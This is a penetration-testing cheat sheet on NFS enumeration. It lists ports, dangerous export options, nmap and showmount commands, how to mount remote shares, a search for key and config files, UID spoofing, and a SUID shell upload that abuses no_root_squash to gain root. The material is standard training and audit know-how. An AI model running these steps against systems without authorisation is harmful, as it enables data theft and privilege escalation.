---
title: 'NFS Enumeration'
description: 'Versions, dangerous exports, mounting shares, and no_root_squash privilege escalation'
category: 'Network'
pubDate: '2026-12-29'
---

`Network File System` (NFS) is a network file system developed by Sun Microsystems, serving the same purpose as SMB — accessing file systems over a network as if they were local — but using an entirely different protocol. It's used between Linux and Unix systems, so NFS clients cannot communicate directly with SMB servers. NFSv3 authenticates the client *computer*; NFSv4 changes this to authenticate the *user*, much like SMB.

## Protocol Overview

- **Ports**: TCP/UDP 111 (RPC), TCP/UDP 2049 (NFS)
- **Authentication**: NFSv3 authenticates the computer, NFSv4 authenticates the user

| Version | Features |
|---|---|
| NFSv2 | Older, UDP-based, widely supported |
| NFSv3 | More features, better error reporting |
| NFSv4 | Kerberos, ACLs, stateful, only port 2049, firewall-friendly |

## Key Configuration Files

```bash
/etc/exports              # NFS shares configuration
```

## Export Options

```bash
rw                        # Read/write permissions
ro                        # Read-only permissions
sync                      # Synchronous transfer (slower, safer)
async                     # Asynchronous transfer (faster)
no_subtree_check          # Disable subdirectory checks
root_squash               # Map root to anonymous (security)
no_root_squash            # Keep root privileges (dangerous)
secure                    # Ports below 1024 only
insecure                  # Allow ports above 1024 (dangerous)
nohide                    # Show mounted filesystems
```

## Dangerous Settings

```bash
rw                        # Write access
insecure                  # Ports above 1024
nohide                    # Expose nested mounts
no_root_squash            # Root keeps UID/GID 0
```

## Nmap

```bash
# Basic NFS scan
sudo nmap -p111,2049 -sV -sC <target>

# NFS-specific scripts
sudo nmap --script nfs* <target> -sV -p111,2049
```

Useful NSE scripts:

```bash
nfs-ls                    # List share contents
nfs-showmount             # Show mounted shares
nfs-statfs                # Filesystem statistics
```

## Show Mounted Shares

```bash
showmount -e <target>
showmount -a <target>     # Show clients
showmount -d <target>     # Show directories
```

## RPC Info

```bash
rpcinfo <target>
rpcinfo -p <target>       # Show RPC services
```

## Mount an NFS Share

```bash
# Create mount point
mkdir target-NFS

# Mount share
sudo mount -t nfs <target>:/ ./target-NFS/ -o nolock
sudo mount -t nfs <target>:/share ./target-NFS/ -o nolock

# Mount with specific NFS version
sudo mount -t nfs -o vers=3 <target>:/share ./target-NFS/
sudo mount -t nfs -o vers=4 <target>:/share ./target-NFS/
```

## Explore a Mounted Share

```bash
# Navigate
cd target-NFS
tree .

# List with usernames/groups
ls -l

# List with UIDs/GUIDs
ls -n

# Find writable files
find . -type f -writable
```

## Unmount a Share

```bash
cd ..
sudo umount ./target-NFS
```

## Privilege Escalation Techniques

### UID/GID Manipulation

```bash
# Check file ownership
ls -n /mnt/nfs/

# Create a matching user locally
sudo useradd -u 1000 tempuser
sudo groupadd -g 1000 tempgroup

# Switch to that user and access files with proper permissions
su tempuser
```

### SUID Shell Upload (if `no_root_squash` is set)

```bash
# Compile on attacker machine
gcc -o shell shell.c

# Copy to the NFS share
cp shell /mnt/nfs/

# Set SUID bit (as root)
sudo chown root:root /mnt/nfs/shell
sudo chmod +s /mnt/nfs/shell

# Execute from target via SSH
./shell
```

## Workflow

```bash
# 1. Scan for NFS
nmap -p111,2049 -sV -sC <target>

# 2. List shares
showmount -e <target>

# 3. Detailed enumeration
nmap --script nfs* <target> -p111,2049

# 4. Mount share
mkdir target-NFS
sudo mount -t nfs <target>:/share ./target-NFS/ -o nolock

# 5. Explore
cd target-NFS
ls -la
ls -n
tree .

# 6. Check for sensitive files
find . -name "*.txt" -o -name "*.conf" -o -name "*key*"

# 7. Download interesting files
cp file.txt ~/

# 8. Unmount
cd ..
sudo umount ./target-NFS
```

### Common Issues

```bash
# Permission denied when mounting
sudo mount -t nfs <target>:/share ./target-NFS/ -o nolock,vers=3

# Stale file handle
sudo umount -f ./target-NFS
sudo umount -l ./target-NFS  # Lazy unmount

# Access denied to files
ls -n                         # Check UID/GID
sudo useradd -u <UID> user    # Create a matching user
```
